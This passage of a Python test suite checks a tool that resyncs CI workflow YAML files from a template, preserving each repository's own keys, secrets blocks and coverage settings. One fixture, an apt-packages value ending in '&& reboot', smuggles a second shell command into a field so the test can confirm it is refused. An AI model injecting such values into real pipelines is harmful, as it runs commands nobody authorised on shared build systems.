        "\n  tests-passed:\n"
        "    needs: [tests]\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: echo ok\n"
    )
    dropped = unpreserved_declarations(extended, canonical)
    assert "tests-passed" in dropped
    assert "needs" in dropped


def test_unpreserved_declarations_treats_a_moved_line_as_preserved() -> None:
    """The repair trap FND-604 names.

    The audit script that first caught this reported a merely *moved* line as a
    removal, and reapplying on that reading duplicates a YAML key so only the
    last copy survives. A key present on both sides is preserved, wherever it
    sits — which is why this compares key sets rather than lines.
    """
    canonical = render("tests.yaml", app_name="widget", force_external_runtime="true")
    moved = canonical.replace("      force-external-runtime: true\n", "").replace(
        '      app-image-name: "atlan-widget-app"\n',
        '      app-image-name: "atlan-widget-app"\n'
        "      force-external-runtime: true\n",
    )
    assert moved != canonical, "fixture did not actually move the line"
    assert unpreserved_declarations(moved, canonical) == []


def test_unpreserved_tests_yaml_declarations_allows_the_sub_floor_drop(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A sub-floor coverage line is the one drop that is policy, not loss.

    Letting it reach the generalised guard would invert the coverage rule: the
    resync would refuse, and the sub-floor line would survive every run.
    """
    _raise_floor(monkeypatch, 40)
    canonical = render("tests.yaml", app_name="widget")
    sub_floor = canonical.replace(
        '      app-name: "widget"',
        '      unit-coverage-fail-under: "20"\n      app-name: "widget"',
    )
    assert unpreserved_declarations(sub_floor, canonical) == [
        "unit-coverage-fail-under"
    ]
    assert unpreserved_tests_yaml_declarations(sub_floor, canonical) == []


def test_unpreserved_tests_yaml_declarations_still_stops_an_unparseable_floor() -> None:
    """An unreadable spelling is not a decision anyone made, so it still counts.

    Carving out the key *name* rather than the recognised sub-floor *value*
    would let a typo be deleted silently — the same class of loss as FND-604.
    """
    canonical = render("tests.yaml", app_name="widget")
    bad = canonical.replace(
        '      app-name: "widget"',
        '      unit-coverage-fail-under: ninety\n      app-name: "widget"',
    )
    assert unpreserved_tests_yaml_declarations(bad, canonical) == [
        "unit-coverage-fail-under"
    ]


def test_unpreserved_tests_yaml_declarations_drops_the_retired_agent_name_override() -> (
    None
):
    """A tests.yaml rendered before FND-5743 still resyncs.

    The template used to declare an ``agent_name_override`` dispatch input and
    forward it as ``agent-name-override``; the reusable has ignored that input
    since 2026-07-14. Without the carve-out the key-set guard reads both as
    per-repo declarations and refuses the resync, so the dead field could never
    leave the fleet.
    """
    canonical = render("tests.yaml", app_name="widget")
    old = canonical.replace(
        "      run_e2e:\n",
        "      agent_name_override:\n"
        "        description: |\n"
        "          Override agent-name for the e2e job (default ci-<run_id>).\n"
        "        required: false\n"
        '        default: ""\n'
        "        type: string\n"
        "      run_e2e:\n",
        1,
    ).replace(
        "      base-image-ref: ${{ inputs.base_image_ref }}\n",
        "      base-image-ref: ${{ inputs.base_image_ref }}\n"
        "      agent-name-override: ${{ inputs.agent_name_override }}\n",
    )
    assert unpreserved_declarations(old, canonical) == [
        "agent_name_override",
        "agent-name-override",
    ]
    assert unpreserved_tests_yaml_declarations(old, canonical) == []


@pytest.mark.parametrize(
    "inline",
    [
        '{SDR_TEST_TENANT: "${{ secrets.SDR_TEST_TENANT }}"}',
        "*shared-secrets",
        "&repo-secrets {A: b}",
    ],
    ids=["flow-mapping", "alias", "anchor"],
)
def test_unpreserved_tests_yaml_declarations_stops_an_inline_secrets_mapping(
    inline: str,
) -> None:
    """The one shape invisible to *both* halves of the FND-604 fix.

    An inline ``secrets:`` is not block form, so ``extract_secrets_block``
    returns ``""`` and the re-render emits ``secrets: inherit`` — while
    ``secrets`` is a key on both sides of the key-set comparison, so the
    generalised guard reads the shared name as proof of preservation. Together
    that reproduced the original defect through a different spelling: the
    explicit mapping replaced by an ``inherit`` that can neither compose nor
    rename, and the integration and e2e legs left with no source credentials.
    """
    canonical = render("tests.yaml", app_name="widget")
    text = canonical.replace("    secrets: inherit", f"    secrets: {inline}")
    assert extract_secrets_block(text) == ""
    assert unpreservable_secrets_form(text) == inline
    assert unpreserved_tests_yaml_declarations(text, canonical) == ["secrets"]


@pytest.mark.parametrize(
    "line",
    ["    secrets: inherit", "    secrets: inherit  # composes nothing, by design"],
    ids=["inherit", "inherit-with-comment"],
)
def test_unpreservable_secrets_form_passes_the_canonical_default(line: str) -> None:
    """``inherit`` is what the template emits, so it must not trip the refusal."""
    canonical = render("tests.yaml", app_name="widget")
    text = canonical.replace("    secrets: inherit", line)
    assert unpreservable_secrets_form(text) == ""
    assert unpreserved_tests_yaml_declarations(text, canonical) == []


def test_unpreservable_secrets_form_passes_a_block_mapping() -> None:
    """Block form is spliced verbatim, so it is preserved, not refused.

    The refusal is the fallback for shapes the splice cannot carry; firing it on
    one it *can* would block every repo the FND-604 fix was written to serve.
    """
    canonical = render("tests.yaml", app_name="widget")
    text = canonical.replace("    secrets: inherit", _EXPLICIT_SECRETS)
    assert unpreservable_secrets_form(text) == ""
    assert extract_secrets_block(text) == _EXPLICIT_SECRETS
    # Compared against the re-render --resync would actually write (which carries
    # the block forward), not against the bare canonical: the mapping's own
    # credential names are keys too, and they survive because the block does.
    rerendered = render("tests.yaml", **extract_tests_yaml_params(text))
    assert unpreserved_tests_yaml_declarations(text, rerendered) == []


def test_format_dropped_declarations_bounds_the_list_but_not_the_count() -> None:
    """A refusal nobody reads to the end is the silent failure it replaced."""
    assert format_dropped_declarations(["a", "b"]) == "`a`, `b`"
    formatted = format_dropped_declarations([f"k{i}" for i in range(9)])
    assert formatted.endswith("(+3 more)")
    assert "`k5`" in formatted
    assert "`k6`" not in formatted


# --- Quoted-key coverage (the quoted-key class) ------------------------------


@pytest.mark.parametrize("quote", ['"', "'"], ids=["double", "single"])
def test_quoted_block_secrets_round_trips_through_render(quote: str) -> None:
    """A quoted ``"secrets":`` block is the same declaration as a bare one.

    The guard and both readers used to know the bare spelling only, so a quoted
    block was refused over its *child* key while the block itself was dropped —
    naming the wrong declaration and losing the mapping at once. The quoted
    spelling must splice verbatim and survive the key-set guard, exactly as the
    bare one does.
    """
    canonical = render("tests.yaml", app_name="widget")
    block = _EXPLICIT_SECRETS.replace("secrets:", f"{quote}secrets{quote}:", 1)
    text = canonical.replace("    secrets: inherit", block)
    assert extract_secrets_block(text) == block
    assert unpreservable_secrets_form(text) == ""
    rerendered = render("tests.yaml", **extract_tests_yaml_params(text))
    assert unpreserved_tests_yaml_declarations(text, rerendered) == []


@pytest.mark.parametrize("quote", ['"', "'"], ids=["double", "single"])
def test_quoted_inline_secrets_still_stops_the_resync(quote: str) -> None:
    """A quoted inline mapping is unpreservable, so it must refuse — not vanish.

    Inline form is invisible to the block splice, so the re-render emits
    ``secrets: inherit``. The whole point of the guard is that this downgrade
    refuses; a quoted spelling the readers could not see would have sailed
    through the key-set comparison and been silently replaced.
    """
    canonical = render("tests.yaml", app_name="widget")
    inline = f'    {quote}secrets{quote}: {{SDR_TEST_TENANT: "${{{{ secrets.SDR_TEST_TENANT }}}}"}}'
    text = canonical.replace("    secrets: inherit", inline)
    assert extract_secrets_block(text) == ""
    assert unpreservable_secrets_form(text) != ""
    assert unpreserved_tests_yaml_declarations(text, canonical) == ["secrets"]


@pytest.mark.parametrize("quote", ['"', "'"], ids=["double", "single"])
def test_quoted_force_external_runtime_is_read(quote: str) -> None:
    """A quoted ``"force-external-runtime": true`` must not be silently dropped.

    Read through ``extract_field``, which used to anchor on the bare spelling —
    a quoted key returned ``""`` and ``--resync`` deleted the line, booting the
    connector into ``DaprNotDetectedError`` (FND-65) through a spelling the
    reader missed.
    """
    canonical = render("tests.yaml", app_name="widget")
    text = canonical.replace(
        "      app-name:",
        f"      {quote}force-external-runtime{quote}: true\n      app-name:",
        1,
    )
    assert extract_force_external_runtime(text) == "true"


@pytest.mark.parametrize("quote", ['"', "'"], ids=["double", "single"])
def test_quoted_app_name_is_not_renamed(quote: str) -> None:
    """A quoted ``"app-name"`` must be carried, not reverted to the default.

    The read-back was anchored on the bare spelling of the *key*, so a quoted
    key read as absent and the identity guard then skipped the resync — leaving
    the app's CI config permanently un-resyncable.
    """
    canonical = render("tests.yaml", app_name="widget")
    text = canonical.replace(
        '      app-name: "widget"', f'      {quote}app-name{quote}: "widget"', 1
    )
    assert extract_tests_yaml_params(text)["app_name"] == "widget"


@pytest.mark.parametrize(
    "value", ["widget", "'widget'", '"widget"'], ids=["bare", "single", "double"]
)
def test_app_identity_value_spelling_round_trips(value: str) -> None:
    """Every valid spelling of the app-identity *values* must be carried.

    The key dimension was fixed first; the two readers still demanded a
    double-quoted *value*, so a hand-written ``app-name: widget`` read as absent.
    The identity guard then skipped every ``--resync`` of that file ("drifted too
    far"), leaving the repo's CI config permanently stale — the same
    hand-written-spelling class as the services-script line, which two real repos
    hit. Asserted through the round trip, not just the read, so a value that is
    read but then re-rendered differently still fails.
    """
    canonical = render("tests.yaml", app_name="widget")
    text = canonical.replace(
        '      app-name: "widget"', f"      app-name: {value}", 1
    ).replace(
        '      app-image-name: "atlan-widget-app"',
        f"      app-image-name: {value.replace('widget', 'atlan-widget-app')}",
        1,
    )
    params = extract_tests_yaml_params(text)
    assert params["app_name"] == "widget"
    assert params["app_image_name"] == "atlan-widget-app"
    rendered = render("tests.yaml", **params)
    # The value is carried, the re-render is the canonical spelling, and the
    # guard sees nothing dropped.
    assert '      app-name: "widget"' in rendered
    assert unpreserved_tests_yaml_declarations(text, rendered) == []


@pytest.mark.parametrize(
    "value", ["false", "'false'", '"false"'], ids=["bare", "single", "double"]
)
def test_enable_e2e_value_spelling_round_trips(value: str) -> None:
    """A quoted ``enable-e2e`` must be carried, not dropped to the default.

    Same anchored-on-one-value-spelling defect as the app-identity pair: the
    reader took only a bare ``true``/``false``, so a quoted ``"false"`` read as
    absent and the re-render omitted the line — which, left unguarded, would
    re-enable e2e on a repo that had turned it off. The round-trip guard did
    refuse it, so the resync failed loudly rather than silently; reading the
    value is what lets it succeed instead.
    """
    canonical = render("tests.yaml", app_name="widget", enable_e2e="false")
    text = canonical.replace("      enable-e2e: false", f"      enable-e2e: {value}", 1)
    params = extract_tests_yaml_params(text)
    assert params["enable_e2e"] == "false"
    rendered = render("tests.yaml", **params)
    assert "      enable-e2e: false" in rendered
    assert unpreserved_tests_yaml_declarations(text, rendered) == []


def test_unreadable_enable_e2e_value_is_left_to_the_guard() -> None:
    """A non-boolean ``enable-e2e`` is not guessed at.

    Reading it as ``"true"``/``"false"`` either way would re-render a value the
    file does not declare. Omitting it instead lets the round-trip guard refuse
    the resync, which is the fail-safe direction.
    """
    canonical = render("tests.yaml", app_name="widget", enable_e2e="false")
    text = canonical.replace("      enable-e2e: false", "      enable-e2e: maybe", 1)
    assert "enable_e2e" not in extract_tests_yaml_params(text)


@pytest.mark.parametrize("quote", ['"', "'"], ids=["double", "single"])
def test_extract_field_quoted_value_keeps_spaces(quote: str) -> None:
    """A quoted value containing spaces survives whole.

    Stopping at the first whitespace would hand the caller a truncated value —
    a silent rewrite of the very declaration the reader exists to preserve.
    """
    assert extract_field(f"k: {quote}a b{quote}\n", "k") == "a b"


def test_extract_field_bare_value_stops_at_whitespace() -> None:
    """A bare value still ends at the first whitespace, so a trailing comment
    stays out of it."""
    assert extract_field("k: v # note\n", "k") == "v"


@pytest.mark.parametrize(
    "value",
    ["scripts/svc.sh", "'scripts/svc.sh'", '"scripts/svc.sh"'],
    ids=["bare", "single", "double"],
)
def test_services_script_value_spelling_round_trips(value: str) -> None:
    """Every valid spelling of ``services-script`` yields the same path.

    The single-quoted form is the one that bit: the old reader's bare arm
    excluded only ``"`` and ``#``, so ``'scripts/svc.sh'`` matched *with the
    quotes attached* and was re-rendered into the path itself. The round-trip
    guard cannot catch that — the key is present on both sides, only the value
    changed — so it was a silent corruption rather than a refusal.
    """
    canonical = render(
        "tests.yaml", app_name="widget", services_script="scripts/svc.sh"
    )
    text = canonical.replace(
        '      services-script: "scripts/svc.sh"', f"      services-script: {value}", 1
    )
    params = extract_tests_yaml_params(text)
    assert params["services_script"] == "scripts/svc.sh"
    rendered = render("tests.yaml", **params)
    assert '      services-script: "scripts/svc.sh"' in rendered
    assert unpreserved_tests_yaml_declarations(text, rendered) == []


@pytest.mark.parametrize(
    "value", ["95", "'95'", '"95"'], ids=["bare", "single", "double"]
)
def test_unit_coverage_value_spelling_round_trips(value: str) -> None:
    """A single-quoted coverage floor is preserved like the other two spellings.

    Read as absent it reached the round-trip guard as a dropped declaration, so
    the resync refused instead of preserving an app's own raised coverage bar.
    """
    canonical = render("tests.yaml", app_name="widget", unit_coverage_fail_under="95")
    text = canonical.replace(
        '      unit-coverage-fail-under: "95"',
        f"      unit-coverage-fail-under: {value}",
        1,
    )
    assert extract_declared_unit_coverage_fail_under(text) == "95"
    params = extract_tests_yaml_params(text)
    assert params["unit_coverage_fail_under"] == "95"
    assert (
        unpreserved_tests_yaml_declarations(text, render("tests.yaml", **params)) == []
    )


def test_commented_out_app_name_is_not_read_back() -> None:
    """A commented-out ``app-name`` must not satisfy the read-back.

    It names a value the file no longer declares; reading it would re-render the
    app under a name it had removed. ``structural_lines`` blanks the comment, so
    the scoped read cannot see it and the identity guard skips instead.
    """
    canonical = render("tests.yaml", app_name="widget")
    text = canonical.replace(
        '      app-name: "widget"', '      # app-name: "widget"', 1
    )
    assert "app_name" not in extract_tests_yaml_params(text)


def test_declared_keys_normalises_a_quoted_key() -> None:
    """A quoted key lands in the same set as its bare spelling.

    The guard compares *sets of key names*; a quoted spelling kept distinct
    would read as a dropped declaration on one side and an added one on the
    other, so the same declaration would refuse its own round-trip.
    """
    assert declared_keys('    "secrets":\n      A: b') == ["secrets", "A"]
    assert declared_keys("    'secrets':\n      A: b") == ["secrets", "A"]


# --- Tagged / indent-first scalar headers (the scalar-header class) ----------


@pytest.mark.parametrize(
    "header",
    ["!!str |", "!custom >-", "!<tag:x> |", "|2-", "|2+"],
    ids=[
        "tagged-pipe",
        "tagged-custom",
        "verbatim-tag",
        "indent-first-minus",
        "indent-first-plus",
    ],
)
def test_tagged_and_indent_first_scalar_bodies_are_not_mined(header: str) -> None:
    """A scalar body must stay opaque no matter how its header is spelled.

    ``_BLOCK_SCALAR_RE`` used to know only untagged, chomping-first headers, so
    a ``run: !!str |`` or ``run: |2-`` body was mined as structure — and a
    ``uses:``/``with:`` quoted inside it hoisted into the rendered job, the very
    FND-65-reverse class ``structural_lines`` was added to stop.
    """
    text = (
        "jobs:\n  tests:\n    steps:\n"
        f"      - run: {header}\n"
        "          uses: atlanhq/application-sdk/.github/workflows/tests-reusable.yaml@main\n"
        "          force-external-runtime: true\n"
    )
    assert declared_keys(text) == ["jobs", "tests", "steps", "run"]
    assert extract_force_external_runtime(text) == ""


# ---------------------------------------------------------------------------
# FND-1143: a slot for every remaining tests-reusable.yaml input
#
# The point of these is not that any one input is precious. It is that an input
# with NO slot freezes the repo that passes it: since FND-604 ``--resync``
# refuses the whole file rather than delete a declaration it cannot carry, so
# one unslotted line withholds every structural update the template carries. 25
# of the fleet's 82 tests.yaml files were in that state, across 13 inputs.
# ---------------------------------------------------------------------------


_FND1143_VALUES: dict[str, tuple[str, str]] = {
    # param: (the input line as an app hand-wrote it, expected read-back)
    "timeout_minutes": ("      timeout-minutes: 150", "150"),
    "apt_packages": (
        '      apt-packages: "libkrb5-dev gcc python3-dev"',
        "libkrb5-dev gcc python3-dev",
    ),
    "private_git_deps": ("      private-git-deps: true", "true"),
    "git_lfs_skip_smudge": ("      git-lfs-skip-smudge: true", "true"),
    "lfs": ("      lfs: true", "true"),
    "test_lfs": ("      test-lfs: true", "true"),
    "java_version": ('      java-version: "21"', "21"),
    "health_check_timeout_seconds": (
        '      health-check-timeout-seconds: "180"',
        "180",
    ),
    "container_health_timeout_seconds": (
        '      container-health-timeout-seconds: "240"',
        "240",
    ),
    "runtime_sdk_ref": ('      runtime-sdk-ref: "v3.1.0"', "v3.1.0"),
    "harness_sdk_ref": ('      harness-sdk-ref: "main"', "main"),
    "e2e_test_path": (
        '      e2e-test-path: "tests/e2e/full_dag/"',
        "tests/e2e/full_dag/",
    ),
    "source_available": ("      source-available: false", "false"),
    "source_available_overrides": (
        '      source-available-overrides: "db2zos-e2e=false"',
        "db2zos-e2e=false",
    ),
    "dataforge_datasource": (
        '      dataforge-datasource: "cosmosnosql"',
        "cosmosnosql",
    ),
    "dataforge_mode": ('      dataforge-mode: "managed"', "managed"),
    "dataforge_env_tier": ('      dataforge-env-tier: "dev"', "dev"),
    "dataforge_output_prefix": (
        '      dataforge-output-prefix: "COSMOSNOSQL"',
        "COSMOSNOSQL",
    ),
    "dataforge_hermetic_fallback": (
        '      dataforge-hermetic-fallback: "false"',
        "false",
    ),
    "dataforge_lifecycle": ("      dataforge-lifecycle: true", "true"),
    # FND-3656: the opt-out is the value worth pinning — `true` is the default.
    "two_store": ("      two-store: false", "false"),
}


def _with_inputs(*lines: str) -> str:
    """A minimal tests.yaml whose reusable job passes *lines* as its inputs."""
    body = "".join(f"{line}\n" for line in lines)
    return f"jobs:\n  tests:\n{_REUSABLE_USES}\n    with:\n{body}"


@pytest.mark.parametrize("param", sorted(_FND1143_VALUES))
def test_fnd1143_value_inputs_read_back(param: str) -> None:
    """Each new slot's value survives the read the re-render feeds from.

    Written the way an app wrote it — in the quoting the fleet used — rather
    than by rendering the template back at itself: a fixture rendered from the
    template would pass on a read-back that only works for the exact bytes it
    emits, which is the FND-604 ``services-script`` trap.
    """
    line, expected = _FND1143_VALUES[param]
    assert extract_tests_yaml_params(_with_inputs(line))[param] == expected


@pytest.mark.parametrize("param", sorted(_FND1143_VALUES))
def test_fnd1143_value_inputs_round_trip_through_render(param: str) -> None:
    """Render → read → render must be a fixed point, or the fleet churns a
    ``.bak`` on every resync."""
    _, value = _FND1143_VALUES[param]
    once = render("tests.yaml", app_name="widget", **{param: value})
    params = extract_tests_yaml_params(once)
    assert params[param] == value
    assert render("tests.yaml", **params) == once
    assert unpreserved_tests_yaml_declarations(once, once) == []


@pytest.mark.parametrize(
    "line",
    [
        '      dataforge-datasource: "oracle"',
        "      dataforge-datasource: oracle",
        "      dataforge-datasource: 'oracle'",
    ],
    ids=["double", "bare", "single"],
)
def test_fnd1143_reads_quoted_and_bare(line: str) -> None:
    """The fleet hand-wrote these before any slot existed, in whichever
    spelling — and a read-back that knows one spelling deletes the others
    (FND-604's third gotcha). The re-render normalises to the canonical
    quoting: one-time C002 drift, against losing the value.
    """
    assert (
        extract_tests_yaml_params(_with_inputs(line))["dataforge_datasource"]
        == "oracle"
    )


@pytest.mark.parametrize(
    "line",
    [
        "      timeout-minutes: soon",
        "      private-git-deps: yes",
        '      apt-packages: "libkrb5-dev && reboot"',
        '      e2e-test-path: "tests/e2e/a b"',
    ],
    ids=["non-numeric", "non-boolean", "shell-operator", "space"],
)
def test_fnd1143_unreadable_values_refuse_rather_than_rewrite(line: str) -> None:
    """A value the template cannot re-emit faithfully must read as ABSENT.

    Absent routes the declaration to the round-trip guard, which refuses the
    resync and names it — the safe direction FND-604 established for
    ``unit-coverage-fail-under: ninety``. The unsafe direction is re-rendering
    it as some other value: a shell operator carried into an interpolated
    ``run:`` step, or a path truncated at the first space, neither of which
    anybody wrote.
    """
    text = _with_inputs(line)
    params = extract_tests_yaml_params(text)
    key = line.strip().split(":", 1)[0]
    assert key.replace("-", "_") not in params
    assert key in unpreserved_tests_yaml_declarations(
        text, render("tests.yaml", **params)
    )


def test_fnd1143_block_scalar_inputs_are_spliced_verbatim() -> None:
    """``test-paths`` and ``pytest-args`` are folded scalars in the wild.

    A value-shaped read of one returns the scalar HEADER (``>-``), so both are
    spliced whole like ``secrets_block``. The folded form is not hypothetical:
    it is how the repos that scope their integration run wrote it.
    """
    test_paths = (
        "      test-paths: >-\n"
        "        tests/integration\n"
        "        tests/e2e/test_miner_extraction"
    )
    pytest_args = (
        "      pytest-args: >-\n"
        "        -n auto --dist=loadfile --tb=short -m integration"
    )
    text = (
        f"jobs:\n  tests:\n{_REUSABLE_USES}\n    with:\n{test_paths}\n{pytest_args}\n"
    )
    params = extract_tests_yaml_params(text)
    assert params["test_paths_block"] == test_paths
    assert params["pytest_args_block"] == pytest_args
    rendered = render("tests.yaml", **params)
    assert test_paths in rendered
    assert pytest_args in rendered
    assert unpreserved_tests_yaml_declarations(text, rendered) == []


def test_fnd1143_single_line_test_paths_is_spliced_too() -> None:
    """One repo wrote the same input as a plain quoted scalar.

    The splice is whole-declaration either way, so both forms are preservable
    and neither is normalised into the other.
    """
    line = '      test-paths: "tests/unit"'
    params = extract_tests_yaml_params(_with_inputs(line))
    assert params["test_paths_block"] == line
    assert line in render("tests.yaml", **params)


def test_fnd1143_a_value_input_written_as_a_block_scalar_refuses() -> None:
    """The header-as-value corruption, guarded on the inputs that are NOT
    spliced: reading ``>-`` back as the value would render
    ``apt-packages: ">-"``, which the job's own package-name allowlist then
    fails on."""
    text = _with_inputs("      apt-packages: >-", "        libkrb5-dev gcc")
    params = extract_tests_yaml_params(text)
    assert "apt_packages" not in params
    assert "apt-packages" in unpreserved_tests_yaml_declarations(
        text, render("tests.yaml", **params)
    )


def test_fnd1143_ignores_an_input_of_another_job() -> None:
    """Same scoping as ``force-external-runtime``: hoisting a match from an
    unrelated job into the rendered ``with:`` passes an input nobody declared —
    here a dataforge fetch, and with it a VPN dial, on a repo that never asked
    for one."""
    text = (
        "jobs:\n"
        "  docs:\n"
        "    uses: ./.github/workflows/docs.yaml\n"
        "    with:\n"
        '      dataforge-datasource: "oracle"\n'
        f"  tests:\n{_REUSABLE_USES}\n"
        "    with:\n"
        '      app-name: "widget"\n'
    )
    assert "dataforge_datasource" not in extract_tests_yaml_params(text)


def test_fnd1143_ignores_a_nested_key_of_the_same_name() -> None:
    """Only DIRECT children of ``with:`` are inputs the job passes. A key
    nested inside another input's value is part of that value."""
    text = _with_inputs(
        '      app-name: "widget"',
        "      some-mapping:",
        "        timeout-minutes: 999",
    )
    assert "timeout_minutes" not in extract_tests_yaml_params(text)


def test_fnd1143_ignores_a_commented_input() -> None:
    """A commented line is documentation. Reading it back activates an input
    the repo deliberately left off — and for ``dataforge-datasource`` that
    means dialling the VPN on every e2e leg."""
    text = _with_inputs(
        '      app-name: "widget"',
        '      # dataforge-datasource: "oracle"',
    )
    assert "dataforge_datasource" not in extract_tests_yaml_params(text)


# --- enable-e2e: true restates the default the template omits (FND-4540) ---


def test_redundant_enable_e2e_is_dropped_not_refused() -> None:
    """``enable-e2e: true`` is the reusable's default and the template renders
    no line for it, so a repo that spelled it out was refused on every resync
    and never received a structural update."""
    text = _with_inputs(
        '      app-name: "widget"', "      enable-e2e: true  # the default"
    )
    assert extract_mod.redundant_enable_e2e(text) == "true"
    rendered = render("tests.yaml", **extract_tests_yaml_params(text))
    assert "enable-e2e" not in rendered
    assert unpreserved_tests_yaml_declarations(text, rendered) == []


def test_enable_e2e_false_is_carried_by_its_slot() -> None:
    """``false`` is a real opt-out: the slot keeps it, so nothing is dropped
    and nothing is refused."""
    text = _with_inputs('      app-name: "widget"', "      enable-e2e: false")
    assert extract_mod.redundant_enable_e2e(text) == ""
    rendered = render("tests.yaml", **extract_tests_yaml_params(text))
    assert "enable-e2e: false" in rendered
    assert unpreserved_tests_yaml_declarations(text, rendered) == []


@pytest.mark.parametrize(
    "value",
    ["maybe", '"true"', "'true'", "TRUE"],
    ids=["garbage", "double-quoted", "single-quoted", "shouting"],
)
def test_non_boolean_enable_e2e_still_refuses(value: str) -> None:
    """Not a decision anyone made, so not one to act on. A quoted ``"true"``
    is a YAML string, not the boolean default, so it must not be dropped."""
    text = _with_inputs('      app-name: "widget"', f"      enable-e2e: {value}")
    assert extract_mod.redundant_enable_e2e(text) == ""
    rendered = render("tests.yaml", **extract_tests_yaml_params(text))
    assert "enable-e2e" in unpreserved_tests_yaml_declarations(text, rendered)


# --- install-app-to-tenant: the one input that got a policy drop, not a slot -


def test_redundant_install_app_to_tenant_is_dropped_not_refused() -> None:
    """All nine repos that declared it passed ``true``, which is the reusable's
    own default — so a slot would bake a no-op line into nine canonical files
    while a refusal keeps them frozen out of every structural update. Dropping
    it changes no behaviour and un-freezes them in one resync."""
    text = _with_inputs('      app-name: "widget"', "      install-app-to-tenant: true")
    assert extract_mod.redundant_install_app_to_tenant(text) == "true"
    params = extract_tests_yaml_params(text)
    rendered = render("tests.yaml", **params)
    assert "install-app-to-tenant" not in rendered
    assert unpreserved_tests_yaml_declarations(text, rendered) == []


@pytest.mark.parametrize(
    "value",
    ["false", "TRUE", "maybe", '"true"', "'true'"],
    ids=["opt-out", "shouting", "garbage", "double-quoted", "single-quoted"],
)
def test_non_default_install_app_to_tenant_still_refuses(value: str) -> None:
    """The drop is conditioned on the VALUE, not the key.

    An explicit ``false`` is a real opt-out with no slot to carry it, so it must
    reach the refusal and keep its declaration; a value that is not a boolean at
    all is not a decision anyone made.
    """
    text = _with_inputs(
        '      app-name: "widget"', f"      install-app-to-tenant: {value}"
    )
    assert extract_mod.redundant_install_app_to_tenant(text) == ""
    rendered = render("tests.yaml", **extract_tests_yaml_params(text))
    assert "install-app-to-tenant" in unpreserved_tests_yaml_declarations(
        text, rendered
    )


# ---------------------------------------------------------------------------
# build-and-publish.yaml's lfs (an app vendoring LFS assets into its build)
# ---------------------------------------------------------------------------


def test_extract_build_publish_lfs_round_trips_through_render() -> None:
    """Write side and read side must agree, or the opt-in is deleted by the next
    bootstrap run of an always-overwrite shim.

    This is the one where a broken round-trip is quietest: the gap only bites a
    `release` event, so every PR stays green while the release path is broken.
    """
    rendered = render("build-and-publish.yaml", build_publish_lfs="true")
    assert extract_build_publish_lfs(rendered) == "true"


def test_extract_build_publish_lfs_empty_when_absent() -> None:
    assert extract_build_publish_lfs(render("build-and-publish.yaml")) == ""


def test_extract_build_publish_lfs_empty_for_explicit_false() -> None:
    """``false`` is a second spelling of build-and-publish-app.yaml's own
    default, so it renders no line — same reasoning as the other two."""
    text = "jobs:\n  build-and-publish:\n    with:\n      lfs: false\n"
    assert extract_build_publish_lfs(text) == ""


def test_extract_build_publish_lfs_ignores_commented_opt_in() -> None:
    text = "jobs:\n  build-and-publish:\n    with:\n      # lfs: true\n"
    assert extract_build_publish_lfs(text) == ""


def test_build_publish_default_render_is_unchanged_by_the_slot() -> None:
    """Adding the slot must not churn the repos that do not opt in."""
    rendered = render("build-and-publish.yaml")
    assert "lfs" not in rendered


def test_build_publish_lfs_coexists_with_use_ghcr_base() -> None:
    """Both opt-ins are rendered into the same `with:` block, so a repo that
    self-selected the GHCR base does not lose its LFS checkout (or vice versa)."""
    rendered = render(
        "build-and-publish.yaml", build_publish_lfs="true", use_ghcr_base="true"
    )
    assert "use_ghcr_base: true" in rendered
    assert "lfs: true" in rendered
    assert extract_build_publish_lfs(rendered) == "true"
    assert extract_use_ghcr_base(rendered) == "true"


# --- the retired bump-version `if:` on the `tests` job (FND-3947) ------------


def _canonical_with_tests_if(*body: str) -> tuple[str, str]:
    """(a canonical tests.yaml with ``if: >-`` + *body* put back on the
    ``tests`` job, the current render it resyncs to)."""
    rendered = render(
        "tests.yaml",
        **extract_tests_yaml_params(_with_inputs('      app-name: "widget"')),
    )
    job = rendered.index("\n  tests:\n")
    at = rendered.index("\n    permissions:\n", job) + 1
    block = "".join(f"{line}\n" for line in ("    if: >-", *body))
    return rendered[:at] + block + rendered[at:], rendered


@pytest.mark.parametrize(
    "condition",
    extract_mod.RETIRED_TESTS_JOB_CONDITIONS,
    ids=["fnd-3839", "fnd-3748"],
)
def test_a_retired_bump_condition_is_dropped_not_refused(condition: str) -> None:
    """The canonical render has no ``if`` key any more; refusing on it would
    freeze every repo out of the resync that carries the fix."""
    existing, rendered = _canonical_with_tests_if(f"      {condition}")
    assert "\n    if:" not in rendered
    assert extract_mod.retired_tests_job_condition(existing) == condition
    assert unpreserved_tests_yaml_declarations(existing, rendered) == []


def test_a_retired_condition_folded_over_two_lines_still_matches() -> None:
    existing, _ = _canonical_with_tests_if(
        "      !startsWith(github.head_ref,", "      'bump-version')"
    )
    assert extract_mod.retired_tests_job_condition(existing) == (
        "!startsWith(github.head_ref, 'bump-version')"
    )


@pytest.mark.parametrize(
    "body",
    [
        # A repo's own extra clause.
        ("      !startsWith(github.head_ref, 'bump-version') && github.actor != 'x'",),
        # A different condition altogether.
        ("      github.actor != 'dependabot[bot]'",),
    ],
    ids=["extra-clause", "own-condition"],
)
def test_a_repo_own_tests_condition_still_refuses(body: tuple[str, ...]) -> None:
    existing, rendered = _canonical_with_tests_if(*body)
    assert extract_mod.retired_tests_job_condition(existing) == ""
    assert "if" in unpreserved_tests_yaml_declarations(existing, rendered)


def test_a_second_if_keeps_the_refusal() -> None:
    """The carve-out excuses the one canonical ``if:``; a repo job with its own
    ``if:`` would be deleted by the re-render too."""
    existing, rendered = _canonical_with_tests_if(
        f"      {extract_mod.RETIRED_TESTS_JOB_CONDITIONS[0]}"
    )
    existing += "  extra:\n    if: github.event_name == 'push'\n    runs-on: x\n"
    assert extract_mod.retired_tests_job_condition(existing) == ""
    assert "if" in unpreserved_tests_yaml_declarations(existing, rendered)


def test_the_resync_guard_accepts_every_retired_condition() -> None:
    """The fleet resync's lost-line guard (application-sdk's
    resync_approval_conditions.py) and bootstrap's own refusal must excuse the
    same retired conditions, or one holds what the other lets through."""
    import pathlib
    import sys

    scripts = pathlib.Path(__file__).resolve().parents[3] / ".github/scripts"
    sys.path.insert(0, str(scripts))
    try:
        import resync_approval_conditions as resync
    finally:
        sys.path.remove(str(scripts))
    accepted = resync.ACCEPTED_LINE_DROPS[".github/workflows/tests.yaml"]
    assert set(extract_mod.RETIRED_TESTS_JOB_CONDITIONS) <= set(accepted)
    assert "if: >-" in accepted
